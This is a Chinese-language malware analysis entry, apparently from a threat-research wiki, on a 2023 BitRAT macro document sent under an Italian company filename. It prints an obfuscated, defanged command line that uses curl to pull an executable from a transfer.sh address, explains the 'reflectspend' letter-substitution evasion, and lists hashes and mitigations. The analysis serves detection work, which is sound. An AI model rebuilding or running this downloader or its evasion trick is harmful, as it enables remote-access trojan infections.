# [sample] Windows 2023-09 BitRAT 意大利语商业宏文档 Documento_Orslgroup_S.R.L.doc（单英文词 reflectspend 替换字符与去活 curl 拉取实样）

* **攻击类型**：其他用户行为诱骗（OLE2 恶意宏文档诱导启用宏与关键词替换混淆 · Initial Access / Execution） · 以意大利企业商业公文名义诱导用户启用 Office 宏，在宏脚本中用固定英文词元 `reflectspend` 替换字母 `e` 并混插脱字符 `^` 隐蔽外部下载命令行
* **活跃时间与地区**：2023-09-14（MalwareBazaar 首次捕获时间） · 面向意大利语商业办公终端（交付名采用意大利有限责任公司后缀 `S.R.L.`）；具体波及人数与涉案金额未在原档案披露
* **涉事软件与样本**：
  * **诱饵文档与元数据**：`Documento_Orslgroup_S.R.L_09_2023.doc`（OLE2 Word 97-2003 复合文档，体积 `195,584` 字节；元数据作者名记录为 `Mary`，引用模板 `Normal.dotm`）
  * **恶意家族**：`BitRAT-TokenSubMacro-DOC`（MalwareBazaar 标签：`BitRAT`，商业远控木马）
  * **宏入口与混淆机制**：`ThisDocument` 模块下自动宏入口 `Document_Open`；全串将字符 `e` 替换为固定英文词元 `reflectspend` 并混插 `^` 脱字符
  * **远端分发节点（已去活）**：`hxxps://transfer[.]sh/get/gj04sqKk7O/boat[.]exe`（文档实样字节中以混淆串 `htt^ps://transfreflectspendr[.]sh/...` 存储）
  * **SHA-256**：`17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b`（加密归档包 ZIP SHA-256：`56c674ac363193d36e676199bce552998a8e3fb05f03e853b189548b96da075d`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/BitRAT-TokenSubMacro-DOC_17cfb90deb53_17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/BitRAT-TokenSubMacro-DOC_17cfb90deb531e20.doc`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：意大利语企业公文命名投递

* **行为序列与强迫交互**：
  1. 攻击者以意大利语商业公文及有限责任公司后缀命名恶意 Word 宏文档（`Documento_Orslgroup_S.R.L_09_2023.doc`），针对意大利及欧洲企业财务、业务岗位进行钓鱼投递。
  2. 文档采用旧版 OLE2 二进制格式封装 VBA 工程流（`Macros/ThisDocument`），规避部分基于 XML 文本的浅层文档解析扫描。
* **真实诱骗原话 / 界面文案**：

> **【原文披露之交付文件名】**
> * 原样本归档记录原始交付文件名：`"Documento_Orslgroup_S.R.L_09_2023.doc"`（意大利语企业公文命名：“Orslgroup 有限责任公司文档_09_2023”；原档案未披露外层钓鱼邮件正文与内文图片细节）

#### 阶段 2：诱导启用文档宏触发 `Document_Open`

* **行为序列与强迫交互**：
  1. 受害者在 Microsoft Word 中打开文档时，借助商业公文语境诱导点击受保护视图与“启用内容/启用宏”提示。
  2. 宏权限一旦放行，Word 自动触发 `ThisDocument` 模块中的 `Document_Open` 回调入口。
* **真实诱骗原话 / 界面文案**：原文未披露 Word 文档内嵌提示语（二进制结构内保留 `"Picture 1"` 嵌入图元数据，具体画面文案未在原档案披露）。

#### 阶段 3：单英文词替换还原命令与临时网盘拉取

* **行为序列与强迫交互**：
  1. `Document_Open` 宏代码读取内嵌字符串常量，该常量将所有字母 `e` 替换为无业务关联词 `reflectspend`，并在 `powershell` 与 `curl` 等关键字内部插入脱字符 `^` 规避静态特征匹配。
  2. 运行期通过 VBA 字符串替换逻辑把 `reflectspend` 还原回字母 `e`，随后由命令行解释器发起请求，尝试从公共临时文件托管站点 `transfer[.]sh` 拉取远端可执行载荷 `boat[.]exe`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（命令行组装及远端下载均在后台执行）。

#### 阶段 4：落地执行 `BitRAT` 与静态分析边界

* **行为序列与强迫交互**：
  1. 远端可执行文件落地并运行后，为攻击者提供远程桌面、键盘/媒体监控及窃密控制通道（据原档案与样本库标注归类为商业远控 `BitRAT`）。
  2. 静态边界说明：本地 `.doc` 实样已直接验证 `Document_Open` 入口与 `reflectspend` 混淆下载串，但远端 `boat[.]exe` 二阶段程序未随本单包落盘，其后续远控功能与 `BitRAT` 家族定性依据情报归档记录。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **OLE2 宏流结构与单英文词替换混淆锚点（已去活脱敏）**：
  * 在 `195,584` 字节的 OLE2 复合文档内，实测存在 `Document_Open`、`ThisDocument` 宏入口及以下混淆命令串特征（URL 已去活，命令片段做非可运行脱敏呈现）：
```text
OLE2 结构入口 : Macros/ThisDocument -> Document_Open (关联模板 Normal.dotm)
原始混淆字面量: cmd /c pow^reflectspendrs^hreflectspendll/W 01 c^u^rl htt^ps://transfreflectspendr[.]sh/greflectspendt/gj04sqKk7O/boat[.]reflectspend^xreflectspend -o <输出路径省略>
逻辑还原机制  : 运行期将固定占位词 "reflectspend" 统一替换为字母 "e"，配合 "^" 脱字符逃逸关键字匹配
```
* **对抗原理与防御缓解**：
  * **对抗原理**：利用单一固定合法英文词代替高频元音字母 `e` 并叠加批处理脱字符 `^`，既降低脚本高熵异常度，又精准破坏针对 `powershell`、`curl` 与 `transfer.sh` 的固定特征串匹配。
  * **防御缓解**：默认阻止来自互联网区域 Office 文档的 VBA 宏运行；对 `WINWORD.EXE` 异常派生 `cmd.exe`、`powershell.exe` 或 `curl.exe` 的行为链实施阻断，并针对高频重复无意义英文合成词及异常 `^` 插入特征建立静态启发式检测。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案基于原样本归档记录及本地落盘实样静态核验整理）。
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b/](https://bazaar.abuse.ch/sample/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b/)（来源池：`live_malwarebazaar`；家族标签：`BitRAT`；原始文件名 `Documento_Orslgroup_S.R.L_09_2023.doc`；首次捕获 `2023-09-14`）
  * **SHA-256**：`17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b`（加密归档包 ZIP SHA-256：`56c674ac363193d36e676199bce552998a8e3fb05f03e853b189548b96da075d`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/BitRAT-TokenSubMacro-DOC_17cfb90deb53_17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/BitRAT-TokenSubMacro-DOC_17cfb90deb531e20.doc`
  * **本地历史归档路径**：[17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.doc](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/17cfb90deb531e20/17cfb90deb531e2068d99e671423d8d1bcf8f06a0e2666f0108ca8e8b706dd1b.doc)
